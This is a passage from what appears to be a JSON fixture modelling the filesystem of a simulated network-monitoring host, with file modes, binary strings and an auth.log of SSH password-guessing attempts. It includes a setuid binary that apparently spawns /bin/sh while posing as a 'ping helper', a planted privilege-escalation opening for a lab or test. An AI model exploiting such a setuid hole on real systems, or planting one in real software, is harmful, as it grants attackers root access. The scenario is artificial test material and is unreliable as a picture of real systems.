    "/lib64/ld-linux-x86-64.so.2",
    "libpcap.so.0.8",
    "usage: pcap-trim IN OUT"
   ]
  },
  "/opt/tools/netcheck": {
   "mode": "4755",
   "size": 16904,
   "mtime": "2027-01-09 22:14",
   "fileType": "ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, stripped",
   "strings": [
    "/lib64/ld-linux-x86-64.so.2",
    "setuid",
    "/bin/sh",
    "netcheck: ping helper"
   ]
  },
  "/opt/zeek/logs/current/": {
   "owner": "zeek",
   "group": "zeek",
   "mode": "750"
  },
  "/var/log/": {},
  "/var/log/auth.log": {
   "owner": "syslog",
   "group": "adm",
   "mode": "640",
   "mtime": "2027-01-12 14:41",
   "lines": [
    "Jan 12 13:02:11 kst-nsm-01 sshd[21403]: Accepted publickey for analyst from 10.20.3.25 port 52144 ssh2: ED25519 SHA256:pT4m9cQe2Lr7yVb1Nw8Kd3Hs6Jf0Ua5Xo2Zi7Eg4Rk",
    "Jan 12 13:02:12 kst-nsm-01 sudo:  analyst : TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/systemctl status zeek",
    "Jan 12 13:40:06 kst-nsm-01 sshd[21405]: Invalid user admin from 192.0.2.199 port 58814",
    "Jan 12 13:40:07 kst-nsm-01 sshd[21405]: Failed password for invalid user admin from 192.0.2.199 port 58814 ssh2",
    "Jan 12 13:40:08 kst-nsm-01 sshd[21407]: Invalid user test from 192.0.2.199 port 37596",
    "Jan 12 13:40:09 kst-nsm-01 sshd[21407]: Failed password for invalid user test from 192.0.2.199 port 37596 ssh2",
    "Jan 12 13:40:14 kst-nsm-01 sshd[21411]: Invalid user oracle from 192.0.2.199 port 42233",
    "Jan 12 13:40:15 kst-nsm-01 sshd[21411]: Failed password for invalid user oracle from 192.0.2.199 port 42233 ssh2",
    "Jan 12 13:40:19 kst-nsm-01 sshd[21416]: Invalid user ubuntu from 192.0.2.199 port 40695",
    "Jan 12 13:40:20 kst-nsm-01 sshd[21416]: Failed password for invalid user ubuntu from 192.0.2.199 port 40695 ssh2",
    "Jan 12 13:40:23 kst-nsm-01 sshd[21423]: Invalid user admin from 192.0.2.199 port 59482",
    "Jan 12 13:40:24 kst-nsm-01 sshd[21423]: Failed password for invalid user admin from 192.0.2.199 port 59482 ssh2",
    "Jan 12 13:40:27 kst-nsm-01 sshd[21427]: Invalid user guest from 192.0.2.199 port 55454",
    "Jan 12 13:40:28 kst-nsm-01 sshd[21427]: Failed password for invalid user guest from 192.0.2.199 port 55454 ssh2",
    "Jan 12 13:40:29 kst-nsm-01 sshd[21429]: Invalid user pi from 192.0.2.199 port 40161",
    "Jan 12 13:40:30 kst-nsm-01 sshd[21429]: Failed password for invalid user pi from 192.0.2.199 port 40161 ssh2",
    "Jan 12 13:40:34 kst-nsm-01 sshd[21433]: Invalid user admin from 192.0.2.199 port 37573",
    "Jan 12 13:40:35 kst-nsm-01 sshd[21433]: Failed password for invalid user admin from 192.0.2.199 port 37573 ssh2",
    "Jan 12 13:40:39 kst-nsm-01 sshd[21438]: Invalid user ftpuser from 192.0.2.199 port 44114",
    "Jan 12 13:40:40 kst-nsm-01 sshd[21438]: Failed password for invalid user ftpuser from 192.0.2.199 port 44114 ssh2",
    "Jan 12 13:40:41 kst-nsm-01 sshd[21444]: Invalid user test from 192.0.2.199 port 36187",
    "Jan 12 13:40:42 kst-nsm-01 sshd[21444]: Failed password for invalid user test from 192.0.2.199 port 36187 ssh2",
    "Jan 12 13:40:43 kst-nsm-01 sshd[21449]: Invalid user support from 192.0.2.199 port 55221",
    "Jan 12 13:40:44 kst-nsm-01 sshd[21449]: Failed password for invalid user support from 192.0.2.199 port 55221 ssh2",
    "Jan 12 13:40:48 kst-nsm-01 sshd[21456]: Invalid user admin from 192.0.2.199 port 41209",
    "Jan 12 13:40:49 kst-nsm-01 sshd[21456]: Failed password for invalid user admin from 192.0.2.199 port 41209 ssh2",
    "Jan 12 13:40:56 kst-nsm-01 sshd[21459]: Failed password for root from 198.51.100.77 port 57934 ssh2",
    "Jan 12 13:41:04 kst-nsm-01 sshd[21463]: Failed password for root from 198.51.100.77 port 34123 ssh2",
    "Jan 12 13:41:09 kst-nsm-01 sshd[21469]: Failed password for root from 198.51.100.77 port 48970 ssh2",
    "Jan 12 13:41:17 kst-nsm-01 sshd[21475]: Failed password for root from 198.51.100.77 port 41383 ssh2",
    "Jan 12 14:10:01 kst-nsm-01 CRON[21484]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)",
    "Jan 12 14:10:02 kst-nsm-01 CRON[21484]: pam_unix(cron:session): session closed for user root",
    "Jan 12 14:41:09 kst-nsm-01 sshd[21489]: Accepted publickey for jsmith from 10.10.40.15 port 50122 ssh2: ED25519 SHA256:q3Vx0dJk9mT2bL7cR1wY5nH8sA4fE6uZ0oP3iK9gD2M"
   ]
  },
  "/root/": {
   "mode": "700"
  },
  "/tmp/": {
   "mode": "1777",
   "mtime": "2027-01-12 14:00"
  }
 }
});
